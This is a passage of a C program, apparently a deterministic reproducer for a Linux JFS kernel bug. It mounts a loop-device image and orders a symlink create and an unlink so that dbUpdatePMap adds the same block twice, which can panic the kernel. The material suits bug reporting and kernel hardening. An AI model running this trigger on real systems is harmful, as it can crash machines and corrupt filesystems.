static void cleanup_loop(const char *loop_dev)
{
	int lfd = open(loop_dev, O_RDWR);
	if (lfd >= 0) {
		ioctl(lfd, LOOP_CLR_FD, 0);
		close(lfd);
	}
}

/*
 * The mount options and the operation order decide whether the double add can
 * happen at all, so both are arguments:
 *
 *   argv[1]  mount options, default "errors=continue"
 *   argv[2]  "create-first" (default) or "warmup-first"
 *
 * dbUpdatePMap() takes its "not linked yet" branch only while tblk->lsn is
 * zero, and lmLogInit() leaves log->lsn at zero for a mount with
 * -o nointegrity because the initial LOG_SYNCPT record is never written.  The
 * first transaction on such a mount is therefore the one that can double add,
 * which is why create-first puts the allocating create there instead of
 * spending it on the warmup unlink.
 */
static int jfs_warmup_unlink(void)
{
	const char *path = "/tmp/jfs_mnt/warmup_dir/w";

	printf("[*] Unlinking warmup file %s...\n", path);
	if (unlink(path) < 0) {
		printf("[-] Failed to unlink %s: %s\n", path, strerror(errno));
		return -1;
	}
	printf("[+] Successfully unlinked warmup file %s\n", path);
	return 0;
}

static int jfs_create_symlink(void)
{
	/*
	 * A 300 byte target does not fit in the inode, so the symlink needs a
	 * data block of its own: xtInsert() allocates it in dmap 0 while the
	 * inode extent lands in iag0, which is the same dmap page.
	 */
	char target[301];
	const char *path = "/tmp/jfs_mnt/trigger_dir/sym";

	memset(target, 'A', 300);
	target[300] = '\0';

	printf("[*] Creating 300-byte symlink %s...\n", path);
	if (symlink(target, path) < 0) {
		printf("[-] Failed to symlink %s: %s\n", path, strerror(errno));
		return -1;
	}
	printf("[+] Successfully created symlink %s\n", path);
	return 0;
}

int main(int argc, char **argv)
{
	const char *mount_opts = (argc > 1) ? argv[1] : "errors=continue";
	const char *order = (argc > 2) ? argv[2] : "create-first";
	const int create_first = (strcmp(order, "create-first") == 0);
	const char *img_path = "/tmp/jfs.img";
	const char *mnt_path = "/tmp/jfs_mnt";
	char loop_dev[64];
	int res;

	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[*] Starting deterministic dbUpdatePMap double-add reproducer "
	       "(mount -o %s, %s)...\n", mount_opts, order);

	if (mkdir(mnt_path, 0755) < 0 && errno != EEXIST) {
		printf("[-] Failed to mkdir %s: %s\n", mnt_path, strerror(errno));
		exit(1);
	}

	build_jfs_image(img_path);

	if (setup_loop(img_path, loop_dev, sizeof(loop_dev)) < 0) {
		printf("[-] Failed setup_loop\n");
		unlink(img_path);
		rmdir(mnt_path);
		exit(1);
	}

	res = mount(loop_dev, mnt_path, "jfs", 0, mount_opts);
	if (res < 0) {
		printf("[-] Failed to mount %s on %s with -o %s: %s\n",
		       loop_dev, mnt_path, mount_opts, strerror(errno));
		cleanup_loop(loop_dev);
		unlink(img_path);
		rmdir(mnt_path);
		exit(1);
	}
	printf("[+] Successfully mounted %s on %s with -o %s\n",
	       loop_dev, mnt_path, mount_opts);

	if (create_first) {
		if (jfs_create_symlink() < 0)
			goto fail;
		/* let jfsCommit run txLazyCommit -> txUpdateMap -> dbUpdatePMap */
		sleep(3);
		if (jfs_warmup_unlink() < 0)
			goto fail;
		sleep(3);
	} else {
		if (jfs_warmup_unlink() < 0)
			goto fail;
		/* let jfs_lazycommit finish the COMMIT_DELETE transaction */
		usleep(500000);
		if (jfs_create_symlink() < 0)
			goto fail;
		sleep(3);
	}

	printf("[*] If execution reached here without kernel panic, cleaning up...\n");
	umount2(mnt_path, MNT_DETACH);
	cleanup_loop(loop_dev);
	unlink(img_path);
	rmdir(mnt_path);

	printf("[+] Reproducer finished.\n");
	return 0;

fail:
	umount2(mnt_path, MNT_DETACH);
	cleanup_loop(loop_dev);
	unlink(img_path);
	rmdir(mnt_path);
	return 1;
}
